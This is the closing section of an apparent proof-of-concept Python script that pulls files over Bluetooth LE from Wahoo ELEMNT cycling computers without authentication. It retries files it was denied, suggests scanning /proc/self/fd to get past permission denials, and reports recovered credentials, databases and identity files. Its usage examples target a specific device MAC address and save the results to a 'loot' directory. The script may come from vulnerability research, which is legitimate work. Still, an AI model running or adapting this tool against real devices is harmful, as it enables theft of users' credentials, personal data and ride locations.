        # ── Phase 3: Retry denied files with backoff ────────────────────
        retried_ok = 0
        if args.retry_denied and denied_files:
            print(f"\n{'='*72}")
            print(f"  PHASE 3: Retry denied files with backoff")
            print(f"{'='*72}\n")

            for cat, filepath, desc, prev_result in denied_files:
                short = filepath.split("/")[-1][:45]

                for retry_delay in [2.0, 5.0, 10.0]:
                    await asyncio.sleep(retry_delay)
                    print(f"    retry [{retry_delay}s] {short}", end="", flush=True)

                    content = b""
                    for attempt_path in path_variants(filepath):
                        content, fsize, result, davail = await session.pull_full(
                            attempt_path, timeout_per_chunk=args.timeout,
                        )
                        if content:
                            break

                    if content:
                        rel = filepath.lstrip("/")
                        out_path = outdir / rel
                        out_path.parent.mkdir(parents=True, exist_ok=True)
                        out_path.write_bytes(content)
                        retried_ok += 1
                        stats["ok"] += 1
                        stats["denied"] -= 1
                        stats["bytes"] += len(content)
                        print(f"  RECOVERED {len(content):,d}B")

                        for r in results:
                            if r["path"] == filepath and r["status"] == "denied":
                                r["status"] = "ok"
                                r["size"] = len(content)
                                r["used_path"] = attempt_path
                                r["retried"] = True
                                break
                        break
                    else:
                        print(f"  still denied ({result})")

        # ── Summary ─────────────────────────────────────────────────────
        manifest = {
            "target": target,
            "timestamp": time.strftime("%Y-%m-%dT%H:%M:%S"),
            "version": "v2",
            "mtu": mtu,
            "categories": cats,
            "stats": stats,
            "fd_recovered": fd_recovered,
            "retried_recovered": retried_ok,
            "files": results,
        }
        manifest_path = outdir / "manifest.json"
        manifest_path.write_text(json.dumps(manifest, indent=2))

        print(f"\n{'='*72}")
        print(f"  RESULTS")
        print(f"{'='*72}")
        print(f"  Downloaded:    {stats['ok']:3d} files  ({stats['bytes']:,d} bytes)")
        print(f"    Full:        {stats['ok_full']:3d} files")
        print(f"    Truncated:   {stats['ok_truncated']:3d} files (incomplete transfer)")
        print(f"  Denied:        {stats['denied']:3d} files")
        if fd_recovered:
            print(f"  FD recovered:  {len(fd_recovered):3d} files")
        if retried_ok:
            print(f"  Retry recovered: {retried_ok:3d} files")
        print(f"  Manifest:      {manifest_path}")
        print(f"{'='*72}")

        multi_chunk = [r for r in results if r.get("chunks", 0) > 1]
        if multi_chunk:
            print(f"\n  Multi-chunk transfers ({len(multi_chunk)} files):")
            for r in multi_chunk:
                name = r["path"].split("/")[-1]
                fsize_str = f"/{r['file_size']}B" if r["file_size"] else ""
                status = "TRUNC" if r.get("truncated") else "OK"
                print(f"    {name:50s} {r['size']:>8,d}B{fsize_str} [{r['chunks']}ch] {status}")

        if stats["ok_truncated"]:
            print(f"\n  Truncated files (retry with --timeout 60):")
            for r in results:
                if r.get("truncated"):
                    name = r["path"].split("/")[-1]
                    fsize_str = f"/{r['file_size']}B" if r["file_size"] else ""
                    print(f"    {name:50s} {r['size']:>8,d}B{fsize_str}")

        if stats["ok"]:
            print(f"\n  High-value files recovered:")
            for r in results:
                if r["status"] == "ok" and r["category"] in ("creds", "databases", "identity"):
                    name = r["path"].split("/")[-1]
                    print(f"    [{r['category']:10s}] {name:45s} {r['size']:>8,d}B")

    finally:
        print(f"\n[*] Disconnecting BLE...")
        await client.disconnect()
        print(f"    [+] Done")


def main():
    parser = argparse.ArgumentParser(
        description="Wahoo ELEMNT: improved unauthenticated BLE data exfiltration v2",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Key improvements over v1:
  - Offset-based chunked reads past the 4096B per-transfer cap
  - 5s inter-packet gap timeout (was 3s) to recover last 234B packet
  - Compressed transfer (FLAG_ZIP) fallback for large files
  - /proc/self/fd/ scanning for permission-denied files
  - Retry with exponential backoff for intermittent NO_RESPONSE

categories: creds, config, sensors, databases, identity, logs,
            firmware, rides, gnss

examples:
  # Full exfiltration with all improvements
  uv run poc_ble_exfil_v2.py -t F7:C7:C4:D9:BB:AC -o ./loot_v2

  # Filesystem recon — find rides + databases
  uv run poc_ble_exfil_v2.py -t F7:C7:C4:D9:BB:AC --recon --debug

  # Deeper recon (6 levels, more entries)
  uv run poc_ble_exfil_v2.py -t F7:C7:C4:D9:BB:AC --recon --recon-depth 6

  # With FD scanning for denied files
  uv run poc_ble_exfil_v2.py -t F7:C7:C4:D9:BB:AC --scan-fds

  # Retry denied files + FD scan
  uv run poc_ble_exfil_v2.py -t F7:C7:C4:D9:BB:AC --scan-fds --retry-denied

  # Debug mode (raw packet traces)
  uv run poc_ble_exfil_v2.py -t F7:C7:C4:D9:BB:AC --debug

  # Credentials only with extended timeout
  uv run poc_ble_exfil_v2.py -t F7:C7:C4:D9:BB:AC -c creds --timeout 60

AUTHORIZED SECURITY TESTING ONLY.
""",
    )
    parser.add_argument("target", nargs="?", help="BLE MAC address")
    parser.add_argument("-t", "--target-flag", dest="target_flag", help="BLE MAC address (alt flag)")
    parser.add_argument("-o", "--outdir", default="./wahoo_exfil_v2", help="Output directory")
    parser.add_argument("-c", "--categories", help="Comma-separated categories (default: all)")
    parser.add_argument("--timeout", type=float, default=30.0, help="Per-chunk timeout (default: 30s)")
    parser.add_argument("--delay", type=float, default=1.0, help="Delay between files (default: 1.0s)")
    parser.add_argument("--scan-fds", action="store_true", help="Scan /proc/self/fd/ for denied files")
    parser.add_argument("--retry-denied", action="store_true", help="Retry denied files with backoff")
    parser.add_argument("--max-fd", type=int, default=128, help="Max FD number to probe (default: 128)")
    parser.add_argument("--debug", action="store_true", help="Print raw packet traces")
    parser.add_argument("--list", action="store_true", help="List categories and exit")
    parser.add_argument("--recon", action="store_true", help="Filesystem recon walk (find rides, databases, etc.)")
    parser.add_argument("--recon-depth", type=int, default=4, help="Max directory depth for recon (default: 4)")
    parser.add_argument("--recon-max", type=int, default=5000, help="Max entries per root for recon (default: 5000)")

    args = parser.parse_args()

    if args.list:
        print("Target categories:")
        list_targets()
        sys.exit(0)

    if args.recon:
        asyncio.run(recon(args))
    else:
        asyncio.run(run(args))


if __name__ == "__main__":
    main()
